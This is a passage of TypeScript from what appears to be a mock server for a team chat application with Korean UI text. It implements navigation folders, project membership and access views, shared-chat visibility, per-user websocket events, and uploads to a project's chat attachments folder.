      changed(c, kind)
      return { status: 201, body: out(c, f) }
    }
    h.updateNavFolder = (c) => {
      const f = folderOf(c, c.params.id!)
      f.name = checkName(c, f.kind, c.body.name, f.id)
      changed(c, f.kind)
      return out(c, f)
    }
    h.deleteNavFolder = (c) => {
      const f = folderOf(c, c.params.id!)
      this.navFolders = this.navFolders.filter((x) => x !== f)
      for (const [k, v] of [...this.navItems]) if (v === f.id) this.navItems.delete(k)
      renumber(c, f.kind)
      changed(c, f.kind)
      return { status: 204, body: null }
    }
    h.orderNavFolders = (c) => {
      const kind = c.body.kind as 'chats' | 'rooms'
      const list = mine(c, kind)
      const ids = (c.body.ids as string[]).filter((id) => list.some((f) => f.id === id))
      const ordered = [...ids.map((id) => list.find((f) => f.id === id)!), ...list.filter((f) => !ids.includes(f.id))]
      ordered.forEach((f, i) => (f.position = i))
      changed(c, kind)
      return { items: mine(c).map((f) => out(c, f)) }
    }
    h.setChatFolder = (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id && !x.deletedAt && (this.sharedChats.has(x.id) || (this.chatOwners.get(x.id) ?? c.user.id) === c.user.id)) ?? fail('not_found', 404)
      if (c.body.folderId && !history(c).has(chat.id)) fail('conflict', 409, '트리나 채팅 목록에 있는 채팅만 폴더에 넣을 수 있어요.', undefined, { reason: 'folder_not_in_history' })
      const to = c.body.folderId as string | null
      if (to && folderOf(c, to).kind !== 'chats') fail('not_found', 404)
      if (to) this.navItems.set(key(c.user.id, chat.id), to)
      else this.navItems.delete(key(c.user.id, chat.id))
      const v = withFolder(c.user.id, chat)
      this.sharedSend((uid) => (uid === c.user.id ? { type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat: v } } : null))
      changed(c, 'chats')
      return v
    }
    h.setRoomFolder = (c) => {
      const room = this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)
      if (room.hidden) fail('conflict', 409, undefined, undefined, { reason: 'room_hidden' })
      const to = c.body.folderId as string | null
      if (to && folderOf(c, to).kind !== 'rooms') fail('not_found', 404)
      if (to) this.navItems.set(key(c.user.id, room.id), to)
      else this.navItems.delete(key(c.user.id, room.id))
      changed(c, 'rooms')
      return withFolder(c.user.id, room)
    }
    // each person's copy carries their own folder
    over('listRooms', (c, base) => {
      const r = base(c) as { items: Room[] }
      return { ...r, items: r.items.map((x) => withFolder(c.user.id, x)) }
    })
    over('listChats', (c, base) => {
      const r = base({ ...c, query: { ...c.query, folderId: '' } }) as { items: Chat[]; nextCursor: string | null }
      let items = r.items.map((x) => withFolder(c.user.id, x))
      if (c.query.folderId) items = items.filter((x) => x.folderId === c.query.folderId)
      return { ...r, items }
    })
    // a continuation of a chat in one of my sections starts there too, while it has room (server chat/fork.ts)
    over('forkChat', (c, base) => {
      const out = base(c) as { status: number; body: Chat }
      const f = this.navItems.get(key(c.user.id, c.params.id!))
      if (f && [...this.navItems.values()].filter((v) => v === f).length < NAV_FOLDER_ITEMS_MAX) {
        this.navItems.set(key(c.user.id, out.body.id), f)
        changed(c, 'chats')
      }
      return { ...out, body: withFolder(c.user.id, out.body) }
    })
    over('listChatGroups', (c, base) => {
      const g = base(c) as { pinned: Chat[]; other: { items: Chat[]; nextCursor: string | null }; projects: unknown[] }
      const filed = (x: Chat) => !!this.navItems.get(key(c.user.id, x.id))
      return {
        ...g,
        pinned: g.pinned.map((x) => withFolder(c.user.id, x)),
        folders: mine(c, 'chats').map((f) => {
          const o = out(c, f)
          return { id: o.id, name: o.name, position: o.position, count: o.count, top: o.top, marked: [] }
        }),
        // a filed chat is in its section's group, not its project's (server/src/chat/chat-groups.ts place)
        projects: (g.projects as { top: Chat[]; count: number }[]).map((p) => ({ ...p, top: p.top.filter((x) => !filed(x)), count: p.count - p.top.filter(filed).length })),
        other: { ...g.other, items: g.other.items.filter((x) => !filed(x)) },
      }
    })
    // a room's update carries each person's own folder (rooms/service.ts roomEvent)
    const basePublish = this.publish.bind(this)
    this.publish = (ev) => {
      const room = ev.type === 'room.updated' ? (ev.data as { room?: Room | null }).room : null
      if (!room || ![...this.navItems.keys()].some((k) => k.endsWith(`:${room.id}`))) return basePublish(ev)
      return this.sharedSend((uid) => ({ ...ev, data: { ...ev.data, room: withFolder(uid, room) } }) as ServerEventInput)
    }
    return true
  }

  /** 404; to someone taken out of the project (or who left), with its name (server: noLongerMember, QA TC-1067) */
  notFoundFor(projectId: string | undefined, userId: string): never {
    const name = projectId ? this.formerMembers.get(`${projectId}:${userId}`) : undefined
    return name ? fail('not_found', 404, `You're no longer a member of ${name}.`, undefined, { reason: 'no_longer_member', project: name }) : fail('not_found', 404)
  }
  projectTrashRows(u: User): TrashItem[] {
    return this.projects.filter((p) => this.projectMayRestore(p, u)).map((p) => {
      const m = this.trashMeta.get(p.id)!
      return { id: m.trashId, originalPath: p.folderPath, size: 0, deletedBy: m.by, turnId: null, deletedAt: m.at, purgeAt: new Date(Date.parse(m.at) + 30 * 86_400_000).toISOString(), type: 'folder' as const, project: { id: p.id, name: p.name } }
    })
  }
  /** A project the caller reads, or with `manage` one they manage (routes/chats.ts projectFor): else 404, the same
   * answer as no project */
  projectFor(c: Ctx, manage: boolean): Project {
    const p = this.projects.find((x) => x.id === c.params.id)
    if (!p || !(this.projectSees(p, c.user) || (manage && this.projectManages(p, c.user)))) this.notFoundFor(p?.id, c.user.id)
    return p!
  }
  /** a project whose members the caller may change (its creator, the owner or an admin, also without being a member),
   * like routes/chats.ts mayManage */
  projectToEdit(c: Ctx): Project {
    const p = this.projectFor(c, true)
    if (!this.projectManages(p, c.user)) fail('forbidden', 403, '프로젝트 이름·지침 수정과 삭제는 만든 사람과 관리자만 할 수 있어요.')
    return p
  }
  /** The other settings of a project's own folder a members save takes out (`removeRules`): each must be one there that
   * the members screen does not set, else 400 (chat/project-access.ts proposed) */
  removedRules(pm: { others?: { path: string; subjectType: string; subjectId: string | null; access: string }[] }, p: Project, refs: unknown) {
    const list = (Array.isArray(refs) ? refs : []) as { subjectType: string; subjectId: string | null }[]
    return list.map((x, i) => (pm.others ?? []).find((r) => r.path === p.folderPath && r.subjectType === x.subjectType && (r.subjectId ?? null) === (x.subjectId ?? null)) ?? fail('validation', 400, '이 폴더에 없는 설정이에요.', { [`body.removeRules.${i}`]: 'not an other rule of this folder' }))
  }
  /** GET /api/projects/:id/access, from projectMembers (a project made before on another folder: not editable here).
   * Settings on folders inside it only for someone who reads it; for anyone else counted (otherRulesHidden). */
  projectAccessOf(p: Project, viewer: User) {
    const pm = this.projectMembers.get(p.folderPath)
    const userName = (id: string) => this.users.find((u) => u.id === id)?.name ?? ''
    const subjectName = (r: { subjectType: string; subjectId: string | null }) => r.subjectType === 'user' ? userName(r.subjectId ?? '') : r.subjectType === 'group' ? this.groups.find((g) => g.id === r.subjectId)?.name ?? null : null
    // a group's people who left it: on the group's row (server/src/chat/project-access.ts projectAccess `except`)
    const groupOn = (id: string) => (pm?.participants ?? []).some((x) => x.subjectType === 'group' && this.users.find((u) => u.id === id)?.groupIds.includes(x.subjectId))
    const except = (groupId: string) => (pm?.left ?? []).filter((id) => this.users.find((u) => u.id === id)?.groupIds.includes(groupId)).map((id) => ({ id, name: userName(id) }))
    const left = (pm?.left ?? []).filter((id) => !groupOn(id)).map((id) => ({ id, name: userName(id) }))
    const participants = pm ? [
      ...(pm.creator ? [{ subjectType: 'user' as const, subjectId: pm.creator, name: userName(pm.creator), creator: true }] : []),
      ...pm.participants.map((x) => {
        const ex = x.subjectType === 'group' ? except(x.subjectId) : []
        return { ...x, name: x.subjectType === 'user' ? userName(x.subjectId) : this.groups.find((g) => g.id === x.subjectId)?.name ?? '', ...(ex.length ? { except: ex } : {}) }
      }),
    ] : []
    const reads = this.projectSees(p, viewer)
    const others = pm?.others ?? []
    const otherRules = others.filter((r) => r.path === p.folderPath || reads).map((r) => ({ ...r, name: subjectName(r) }))
    const hidden = (reads ? 0 : others.filter((r) => r.path !== p.folderPath).length) + (pm?.hidden ?? 0)
    return { editable: !!pm && !p.inTrash, participants, otherRules, rulesHash: pm ? `v${pm.version}` : 'v0', people: this.sharedAudience(p).length, ...(hidden ? { otherRulesHidden: hidden } : {}), ...(left.length ? { left } : {}) }
  }

  sharedAudience(p: Project): User[] {
    // while its folder is in the trash nobody reads it
    return p.inTrash ? [] : this.users.filter((u) => u.status === 'active' && this.access(p.folderPath, u) !== 'none')
  }
  /** like server/src/chat/shared.ts Audiences.alone (Project.alone): nobody but `viewer` sees it as a member would
   * (role-blind), so anyone else is the owner or an admin */
  sharedAlone(p: Project, viewer: User): boolean {
    return this.sharedAudience(p).every((u) => u.id === viewer.id || (u.role !== 'member' && this.access(p.folderPath, { ...u, role: 'member' }) === 'none'))
  }
  /** like server/src/chat/projects.ts mayEditProject: its creator, or an admin who can write its folder */
  sharedMayEdit(p: Project, u: User): boolean {
    return p.createdBy?.id === u.id || (u.role !== 'member' && this.access(p.folderPath, u) === 'write')
  }
  /** like server/src/uploads/shared-chat.ts mayUploadShared: the person may write the project's chat attachments folder
   * (and safe operations are off) */
  sharedMayUpload(p: Project, u: User): boolean {
    return !this.allConfidential && this.access(`${p.folderPath}/${CHAT_FILES_FOLDER[this.settings.defaultLocale as Locale] ?? CHAT_FILES_FOLDER.en}`, u) === 'write'
  }
  sharedProjectOut(p: Project, viewer?: User): Project {
    const personal = p.folderPath.startsWith('users/')
    // every team project shares its new chats (docs/DECISIONS.md "Team project chats shared by default")
    const shareChats = !personal
    // who changes its members (server/src/chat/project-access.ts membersView): a team project made here (projectMembers),
    // in place, by its creator (while active) or an admin
    const pm = this.projectMembers.get(p.folderPath)
    const creator = this.users.find((u) => u.id === p.createdBy?.id && u.status === 'active')
    const canManage = !!viewer && this.projectManages(p, viewer)
    const members = personal ? {} : { membersEditable: !!pm && !p.inTrash && !!viewer && (this.sharedMayEdit(p, viewer) || canManage), creatorChangesMembers: !!pm && !p.inTrash && !!creator }
    // the owner or an admin who manages it without reading it (or one in the trash): its name, creator and member count,
    // nothing of its contents (routes/chats.ts projectOut)
    if (viewer && !this.projectSees(p, viewer)) return { ...p, instructions: '', canEdit: false, member: false, canManage, shareChats, audience: this.sharedAudience(p).length, ...members }
    // a member may leave it, the last one not (server/src/chat/project-leave.ts leaveState)
    const leave = !personal && pm && !p.inTrash && viewer ? { leave: this.sharedAudience(p).some((u) => u.id !== viewer.id) ? 'yes' as const : 'last' as const } : {}
    return { ...p, canManage, shareChats, audience: this.sharedAudience(p).length, ...leave,
      sharedChats: this.chats.filter((c) => c.projectId === p.id && !c.deletedAt && this.sharedChats.has(c.id)).length,
      ...(viewer && shareChats ? { chatUploads: this.sharedMayUpload(p, viewer) } : {}), ...members,
      // only for someone who may read its rules anyway (server/src/chat/project-access.ts membersView)
      ...(!personal && viewer && (members.membersEditable || viewer.role !== 'member') && this.sharedAlone(p, viewer) ? { alone: true as const } : {}),
      // the audience apart, for the owner and admins only (membersView)
      ...(!personal && viewer && viewer.role !== 'member' ? { audienceSplit: this.splitOf(this.sharedAudience(p), (u) => this.access(p.folderPath, u) !== 'none') } : {}) }
  }
  /** like server/src/policy/access.ts splitOf: of `readers`, a member counts by the rules, the owner or an admin only when
   * `reads` says they would read it as a member (role-blind) */
  splitOf(readers: User[], reads: (u: User) => boolean): { direct: number; byRole: number } {
    const direct = readers.filter((u) => u.role === 'member' || reads({ ...u, role: 'member' })).length
    return { direct, byRole: readers.length - direct }
  }
  /** The chat as `viewer` sees it (null: they cannot see its project); a chat of one person as it is. */
  sharedView(chat: Chat, viewer: User): Chat | null {
    const s = this.sharedChats.get(chat.id)
    if (!s) return chat
    const p = this.projects.find((x) => x.id === s.projectId)
    if (!p || !this.projectSees(p, viewer)) return null
    const { waiting: _w, unseen: _u, shared: _s, ...rest } = chat
    const runner = s.runner && s.runner !== viewer.id ? this.users.find((u) => u.id === s.runner) : undefined
    return {
      ...rest,
      ...(s.runner === viewer.id && s.waiting ? { waiting: true as const } : {}),
      ...(runner && s.waiting ? { waitsFor: runner.name } : {}),
      ...(chat.unseen && s.by.id === viewer.id ? { unseen: true as const } : {}),
      shared: {
        by: s.by,
        audience: this.sharedAudience(p).length,
        answering: runner ? { name: runner.name, ...(s.waiting ? { waiting: true as const } : {}) } : null,
        ...this.othersWaiting(chat.id, viewer.id),
        mine: s.by.id === viewer.id || this.messages.some((m) => m.chatId === chat.id && m.role === 'user' && m.author?.id === viewer.id),
        canDelete: s.by.id === viewer.id || this.sharedMayEdit(p, viewer),
        canUpload: this.sharedMayUpload(p, viewer),
      },
    }
  }
  /** The others who wrote in a shared chat, for `viewer`'s list rows (chat/shared.ts chatPeople): the most recent writer
   * first, at most 3, never the viewer, and how many */
  sharedPeople(chatId: string, viewer: string): { people: { id: string; name: string }[]; peopleCount: number } {
    const last = new Map<string, number>()
    this.messages.forEach((m, i) => { if (m.chatId === chatId && m.role === 'user' && m.author && m.author.id !== viewer) last.set(m.author.id, i) })
    const ids = [...last].sort((a, b) => b[1] - a[1]).map(([id]) => id)
    return { people: ids.slice(0, 3).map((id) => ({ id, name: this.users.find((u) => u.id === id)?.name ?? id })), peopleCount: ids.length }
  }
  /** One event per window, each made for that window's person (null: none for them); seq goes on as for any event. */
  sharedSend(make: (userId: string) => ServerEventInput | null) {
    for (const ws of this.sockets) {
      const made = make(ws.data.user)
      if (!made) continue
      const ev = this.withLevel(made, ws.data.user)
      const full = { ...ev, seq: ++this.seq, at: Date.now() }
      ServerEvent.parse(full)
      ws.send(JSON.stringify(full))
    }
  }

  private installSharedChats() {
    const h = this.handlers
    const over = (name: ApiName, fn: (c: Ctx, base: Handler) => unknown) => {
      const base = h[name]!
      h[name] = (c) => fn(c, base)
    }
    const shared = (id: string | undefined) => (id ? this.sharedChats.get(id) : undefined)
    const chatOf = (id: string) => this.chats.find((x) => x.id === id) ?? fail('not_found', 404)
    // every route of a shared chat answers as chat/shared.ts chatFor does: a project in the trash tells its members why,
    // and someone taken out of its project (or who left) hears which project (QA TC-1067, TC-1403)
    const view = (chat: Chat, u: User) => {
      const v = this.sharedView(chat, u)
      if (v) return v
      const sc = this.sharedChats.get(chat.id)
      const tp = sc ? project(sc) : undefined
      if (tp?.inTrash && this.projectWasMember(tp, u)) fail('not_found', 404, undefined, undefined, { reason: 'project_in_trash', projectId: tp.id })
      return tp && !chat.deletedAt ? this.notFoundFor(tp.id, u.id) : fail('not_found', 404)
    }
    const nameOf = (id: string) => this.users.find((u) => u.id === id)?.name ?? ''
    const project = (s: { projectId: string }) => this.projects.find((p) => p.id === s.projectId)

    const baseReset = this.reset.bind(this)
    this.reset = (o) => {
      for (const release of this.sharedHolds.values()) release()
      this.sharedChats = new Map()
      this.chatOwners = new Map()
      this.sharedDeletedBy = new Map()
      this.sharedHolds = new Map()
      this.sharedWaitingPlaces = new Map()
      baseReset(o)
    }
    // the events of a shared chat: chat.updated to everyone who sees it (their own view); the answer's text, steps and
    // end to everyone who sees it too (chat/live-answer.ts: a step without its detail, the end without usage); the rest
    // (cards, queue positions) to the runner
    const basePublish = this.publish.bind(this)
    this.publish = (ev) => {
      const chatId = (ev.data as { chatId?: unknown }).chatId
      const s = typeof chatId === 'string' ? this.sharedChats.get(chatId) : undefined
      if (!s) return basePublish(ev)
      if (ev.type === 'chat.updated') {
        const d = ev.data
        const p = project(s)
        return this.sharedSend((uid) => {
          const u = this.users.find((x) => x.id === uid)
          if (!u) return null
          if (!d.chat) return p && this.access(p.folderPath, u) !== 'none' ? ev : null
          const v = this.sharedView(d.chat, u)
          // the rows' faces come with chat.updated too (runtime.ts publishChat)
          return v ? ({ ...ev, data: { ...d, chat: d.change === 'deleted' ? v : { ...v, shared: { ...v.shared!, ...this.sharedPeople(d.chat.id, uid) } } } } as ServerEventInput) : null
        })
      }
      const to = s.runner ?? s.by.id
      // people messages go to everyone who sees the chat (server/src/chat/people-messages.ts)
      if (ev.type === 'chat.people') {
        const p = project(s)
        const sees = new Set([s.by.id, ...(p ? this.sharedAudience(p).map((u) => u.id) : this.peopleAudience(chatId as string))])
        return this.sharedSend((uid) => (sees.has(uid) ? ev : null))
      }
      if (ev.type === 'message.delta' || ev.type === 'message.step' || ev.type === 'message.done') {
        const p = project(s)
        const sees = new Set(p ? this.sharedAudience(p).map((u) => u.id) : [])
        return this.sharedSend((uid) => {
          if (uid === to) return ev
          if (!sees.has(uid)) return null
          if (ev.type === 'message.step') { const { detail: _d, ...step } = ev.data.step; return { ...ev, data: { ...ev.data, step } } }
          if (ev.type === 'message.done') return { ...ev, data: { ...ev.data, message: { ...ev.data.message, usage: null } } }
          return ev
        })
      }
      return this.sharedSend((uid) => (uid === to ? ev : null))
    }
    const baseControl = this.testControl.bind(this)
    this.testControl = async (p, req) => {
      // a folder taken away: whoever saw a shared chat of a project there hears it is gone, by its id alone (like
      // admin/folders.ts afterAccessChange)
      if (p === '/__test/revoke') {
        const saw = [...this.sharedChats].flatMap(([id, x]) => { const pj = project(x); return pj && !this.chats.find((c) => c.id === id)?.deletedAt ? [{ id, pj, people: this.sharedAudience(pj).map((u) => u.id) }] : [] })
        const out = await baseControl(p, req)
        for (const x of saw) {
          const now = new Set(this.sharedAudience(x.pj).map((u) => u.id))
          this.sharedSend((uid) => (x.people.includes(uid) && !now.has(uid) ? { type: 'chat.updated', data: { chatId: x.id, change: 'deleted', chat: null } } : null))
        }
        return out
      }
      if (p !== '/__test/shared-release') return baseControl(p, req)
      const body = (await req.json().catch(() => ({}))) as { chatId?: string }
      for (const [id, release] of [...this.sharedHolds]) if (!body.chatId || body.chatId === id) { this.sharedHolds.delete(id); release() }
      return Response.json({ ok: true })
    }

    over('listProjects', (c, base) => ({ items: (base(c) as { items: Project[] }).items.map((p) => this.sharedProjectOut(p, c.user)) }))
    over('getProject', (c, base) => this.sharedProjectOut(base(c) as Project, c.user))
    over('updateProject', (c, base) => {
      const p = this.projects.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const { shareChats, ...rest } = c.body as { shareChats?: boolean }
      if (shareChats !== undefined) {
        if (p.folderPath.startsWith('users/')) fail('conflict', 409, '개인 프로젝트의 채팅은 공유할 수 없어요.', { 'body.shareChats': 'project_personal' }, { reason: 'project_personal' })
        // the switch is gone: off is refused, on is what it is already
        if (!shareChats) fail('conflict', 409, "팀 프로젝트의 새 채팅은 언제나 멤버와 공유돼요. 나만 볼 채팅은 시작할 때 '나만 보기'를 켜 주세요.", { 'body.shareChats': 'share_chats_always' }, { reason: 'share_chats_always' })
      }
      return this.sharedProjectOut(base({ ...c, body: rest }) as Project, c.user)
    })
    // its shared chats go to their creators' trash, as chats of theirs without project (one whose creator cannot see
    // the project goes for good); everyone else who saw one hears it is gone
    over('deleteProject', (c, base) => {
      const pj = this.projects.find((x) => x.id === c.params.id)
      // to the trash with its folder: its shared chats leave everyone's lists until it comes back
      if (pj && this.projectMembers.has(pj.folderPath) && !pj.inTrash) {
        const audience = this.sharedAudience(pj).map((u) => u.id)
        const out = base(c)
        for (const x of this.chats.filter((y) => y.projectId === pj.id && this.sharedChats.has(y.id))) this.sharedSend((uid) => (audience.includes(uid) ? { type: 'chat.updated', data: { chatId: x.id, change: 'deleted', chat: null } } : null))
        return out
      }
      const audience = pj ? this.sharedAudience(pj).map((u) => u.id) : []
      const shared = this.chats.filter((x) => x.projectId === c.params.id && this.sharedChats.has(x.id))
      const by = (x: Chat) => this.sharedChats.get(x.id)!.by.id
      const keeps = (x: Chat) => { const u = this.users.find((y) => y.id === by(x)); return !!pj && !!u && this.access(pj.folderPath, u) !== 'none' }
      if (pj) this.projectFor(c, true)
      const kept = shared.filter(keeps)
      for (const x of shared) this.sharedSend((uid) => (audience.includes(uid) && !(kept.includes(x) && uid === by(x)) ? { type: 'chat.updated', data: { chatId: x.id, change: 'purged', chat: null } } : null))
      for (const x of kept) {
        const creator = by(x)
        this.sharedChats.delete(x.id)
        x.projectId = null
        if (x.deletedAt) continue
        x.deletedAt = now()
        this.sharedDeletedBy.set(x.id, c.user.id)
        this.sharedSend((uid) => (uid === creator ? { type: 'chat.updated', data: { chatId: x.id, change: 'deleted', chat: x } } : null))
      }
      for (const x of shared) if (!kept.includes(x)) this.sharedChats.delete(x.id)
      this.chats = this.chats.filter((x) => !shared.includes(x) || kept.includes(x))
      return base(c)
    })

    /** a chat of one person made here by someone else: not this viewer's to see */
    const othersPrivate = (id: string, u: User) => !this.sharedChats.has(id) && (this.chatOwners.get(id) ?? u.id) !== u.id
    over('listChats', (c, base) => {
      const out = base(c) as { items: Chat[]; nextCursor: string | null }
      const items = out.items.flatMap((x) => {
        if (othersPrivate(x.id, c.user)) return []
        if (!this.sharedChats.has(x.id)) return [x]
        const v = this.sharedView(x, c.user)
        if (!v) return []
        // the trash: its creator's, and the deleter's while they may restore it
        if (x.deletedAt) return v.shared!.by.id === c.user.id || (this.sharedDeletedBy.get(x.id) === c.user.id && v.shared!.canDelete) ? [v] : []
        // every list but the trash: the others who wrote in it (routes/chats.ts listChats)
        const withPeople = { ...v, shared: { ...v.shared!, ...this.sharedPeople(x.id, c.user.id) } }
        if (!c.query.projectId) return v.shared!.mine ? [withPeople] : []
        return [withPeople]
      })
      return { ...out, items }
    })
    // the Trina list's groups (server/src/chat/chat-groups.ts), from the viewer's own list: pinned › project › other (the
    // mock has no list folders); the projects with activity in the last 14 days, at most 8; `marked` the rows that mark
    h.listChatGroups = (c) => {
      const all = (h.listChats!({ ...c, query: {} }) as { items: Chat[] }).items.filter((x) => !(!x.title && x.createdAt === x.updatedAt && x.runState === 'idle'))
      const sees = (id: string | null) => { const p = id ? this.projects.find((x) => x.id === id) : undefined; return p && !p.inTrash && this.projectSees(p, c.user) ? p : undefined }
      const newest = (list: Chat[]) => [...list].sort((a, b) => b.updatedAt.localeCompare(a.updatedAt) || b.id.localeCompare(a.id))
      const pinned = all.filter((x) => x.pinnedAt).sort((a, b) => b.pinnedAt!.localeCompare(a.pinnedAt!))
      const rest = newest(all.filter((x) => !x.pinnedAt))
      const by = new Map<string, Chat[]>()
      const other: Chat[] = []
      for (const x of rest) { const p = sees(x.projectId); if (p) (by.get(p.id) ?? by.set(p.id, []).get(p.id)!).push(x); else other.push(x) }
      const since = new Date(Date.now() - 14 * 86_400_000).toISOString(), fold = new Date(Date.now() - 7 * 86_400_000).toISOString()
      const marks = (list: Chat[]) => list.filter((x) => x.waiting || x.unseen || x.runState !== 'idle').map((x) => ({ id: x.id, runState: x.runState, ...(x.waiting ? { waiting: x.waiting } : {}), ...(x.unseen ? { unseen: x.unseen } : {}), ...(x.lastOutcome ? { lastOutcome: x.lastOutcome } : {}) }))
      const projects = [...by.entries()].filter(([, l]) => l[0]!.updatedAt >= since).sort((a, b) => b[1][0]!.updatedAt.localeCompare(a[1][0]!.updatedAt)).slice(0, 8)
        .map(([id, l]) => ({ projectId: id, name: sees(id)!.name, lastActivityAt: l[0]!.updatedAt, folded: l[0]!.updatedAt < fold, count: l.length, top: l.slice(0, 3), marked: marks(l) }))
      const visible = this.projects.filter((p) => !p.inTrash && this.projectSees(p, c.user))
      // every project I can see with chats I can open there (the 프로젝트 panel's meta line): mine and its shared chats,
      // also ones I never wrote in; never another person's private chat (server/src/chat/chat-groups.ts projectActivity)
      const projectActivity = visible.flatMap((p) => {
        const l = newest((h.listChats!({ ...c, query: { projectId: p.id, limit: '200' } }) as { items: Chat[] }).items.filter((x) => !x.deletedAt && !(!x.title && x.createdAt === x.updatedAt && x.runState === 'idle')))
        return l.length ? [{ projectId: p.id, count: l.length, lastActivityAt: l[0]!.updatedAt }] : []
      })
      return { pinned, folders: [], projects, projectsMore: Math.max(0, visible.length - projects.length), other: { items: other.slice(0, 50), nextCursor: null }, projectActivity }
    }
    over('createChat', (c, base) => {
      const out = base(c) as { status: number; body: Chat }
      this.chatOwners.set(out.body.id, c.user.id)
      const p = c.body.projectId ? this.projects.find((x) => x.id === c.body.projectId) : undefined
      // a new chat is told to my windows, as the server does (routes/chats.ts createChat: publishChat 'created'), so the
      // 트리나 list reads its groups again and shows the chat while its first answer runs
      // a team project's new chat is shared unless it starts "Only me" (`private`)
      if (!p || (c.body as { private?: boolean }).private || p.folderPath.startsWith('users/') || p.inTrash || this.allConfidential) {
        this.sharedSend((userId) => (userId === c.user.id ? { type: 'chat.updated', data: { chatId: out.body.id, change: 'created', chat: out.body } } : null))
        return out
      }
      this.sharedChats.set(out.body.id, { by: { id: c.user.id, name: c.user.name }, projectId: p.id, runner: null, waiting: false })
      this.publish({ type: 'chat.updated', data: { chatId: out.body.id, change: 'created', chat: out.body } })
      return { ...out, body: view(out.body, c.user) }
    })
    over('getChat', (c, base) => {
      const x = base(c) as Chat
      if (othersPrivate(x.id, c.user)) fail('not_found', 404)
      return this.sharedChats.has(x.id) ? view(x, c.user) : x
    })
    // a fork is told to my windows only (routes/chats.ts forkChat: publishChat 'created')
    over('forkChat', (c, base) => {
      const out = base(c) as { status: number; body: Chat }
      this.sharedSend((userId) => (userId === c.user.id ? { type: 'chat.updated', data: { chatId: out.body.id, change: 'created', chat: out.body } } : null))
      return out
    })
    over('listMessages', (c, base) => {
      if (shared(c.params.id)) view(chatOf(c.params.id!), c.user)
      else if (othersPrivate(c.params.id!, c.user)) fail('not_found', 404)
      return base(c)
    })
    over('markChatSeen', (c, base) => {
      const s = shared(c.params.id)
      if (!s) return base(c)
      const x = view(chatOf(c.params.id!), c.user)
      return s.by.id === c.user.id ? view(base(c) as Chat, c.user) : x
    })
    over('updateChat', (c, base) => {
      const s = shared(c.params.id)
      if (!s) {
        // my chat: my windows hear it (routes/chats.ts updateChat: publishChat), saying where it rows in my history
        // (forkParents [] for a top-level row: chat/shared.ts liveChat)
        const out = base(c) as Chat
        this.sharedSend((userId) => (userId === c.user.id ? { type: 'chat.updated', data: { chatId: out.id, change: 'updated', chat: { ...out, forkParents: out.forkParents ?? [] } } } : null))
        return out
      }
      const chat = view(chatOf(c.params.id!), c.user)
      if (s.by.id !== c.user.id) fail('forbidden', 403, '공유 채팅의 이름과 엔진은 만든 사람만 바꿀 수 있어요.', undefined, { reason: 'shared_chat_creator' })
      if (c.body.projectId !== undefined && c.body.projectId !== chat.projectId) fail('conflict', 409, '공유 채팅은 다른 프로젝트로 옮길 수 없어요.', { 'body.projectId': 'shared_chat_move' }, { reason: 'shared_chat_move' })
      const out = base(c) as Chat
      this.publish({ type: 'chat.updated', data: { chatId: out.id, change: 'updated', chat: out } })
      return view(out, c.user)
    })
    over('deleteChat', (c, base) => {
      const s = shared(c.params.id)
      if (!s) return base(c)
      if (!view(chatOf(c.params.id!), c.user).shared!.canDelete) fail('forbidden', 403, '공유 채팅은 만든 사람이나 프로젝트를 고칠 수 있는 사람만 지울 수 있어요.', undefined, { reason: 'shared_chat_manage' })
      const out = base(c)
      this.sharedDeletedBy.set(c.params.id!, c.user.id)
      this.publish({ type: 'chat.updated', data: { chatId: c.params.id!, change: 'deleted', chat: null } })
      return out
    })
    over('restoreChat', (c, base) => {
      const s = shared(c.params.id)
      if (!s) return base(c)
      if (!view(chatOf(c.params.id!), c.user).shared!.canDelete) fail('forbidden', 403, '공유 채팅은 만든 사람이나 프로젝트를 고칠 수 있는 사람만 지울 수 있어요.', undefined, { reason: 'shared_chat_manage' })
      const out = base(c) as Chat
      this.sharedDeletedBy.delete(out.id)
      this.publish({ type: 'chat.updated', data: { chatId: out.id, change: 'restored', chat: out } })
      return view(out, c.user)
    })
    over('listTurnRequests', (c, base) => {
      const s = shared(c.params.id)
      return s && s.runner !== c.user.id ? { items: [] } : base(c)
    })
    over('answerTurn', (c, base) => {
      const open = this.openAsks.get(c.params.id!)
      const s = open ? shared(open.chatId) : undefined
      if (s && s.runner !== c.user.id) fail('forbidden', 403, '질문한 사람만 이 카드에 답할 수 있어요.')
      return base(c)
    })
    // a shared chat: a file from the computer is saved in the project folder and attached as a team file, like
    // server/src/uploads/shared-chat.ts: <project folder>/채팅 첨부/ (in the team's language), a taken name or an
    // instruction file's name gets " (2)"; 403 shared_upload_read_only without write access there, 409 safe_ops while
    // safe operations are on
    const uploadFolder = (chatId: string, u: User) => {
      const p = project(shared(chatId)!) ?? fail('not_found', 404)
      view(chatOf(chatId), u)
      if (this.allConfidential) fail('conflict', 409, CHAT_TEXT.sharedChatSafeOps.ko, undefined, { reason: 'safe_ops' })
      const folder = `${p.folderPath}/${CHAT_FILES_FOLDER[this.settings.defaultLocale as Locale] ?? CHAT_FILES_FOLDER.en}`
      if (this.access(folder, u) !== 'write') fail('forbidden', 403, FILE_MSG.sharedUploadReadOnly.ko, undefined, { reason: 'shared_upload_read_only' })
      return folder
    }
    const saveShared = (chatId: string, name: string, data: Uint8Array, u: User) => {
      const folder = uploadFolder(chatId, u)
      if (!this.files.has(folder)) this.files.set(folder, { type: 'folder', mtime: now() })
      const want = `${folder}/${name}`
      const path = this.files.has(want) || /^(CLAUDE|AGENTS|GEMINI|SKILL)\.md$/i.test(name) ? this.freePath(want) : want
      this.putFile(path, data)
      const mime = mimeOf(path) ?? 'application/octet-stream'
      const a: Attachment & { data: Uint8Array } = { id: uuidv7(), name: path.slice(path.lastIndexOf('/') + 1), path, size: data.byteLength, mime, kind: mime.startsWith('image/') ? 'image' : 'other', source: 'team',
        sha256: new Bun.CryptoHasher('sha256').update(data).digest('hex'), data }
      this.attachments.set(a.id, a)
      this.savedUploads.set(a.id, { path, by: u.id })
      const { data: _d, ...out } = a
      return out
    }
    over('uploadAttachment', async (c, base) => {
      const chatId = (c.body as { chatId?: string }).chatId
      // (a chat shared with people keeps the file with the chat: makeAttachment)
      if (!shared(chatId) || this.peopleShared.has(chatId!)) return base(c)
      const data = new Uint8Array(await c.file!.arrayBuffer())
      await this.uploadAnswer()
      return { status: 201, body: saveShared(chatId!, c.body.name ?? c.file!.name, data, c.user) }
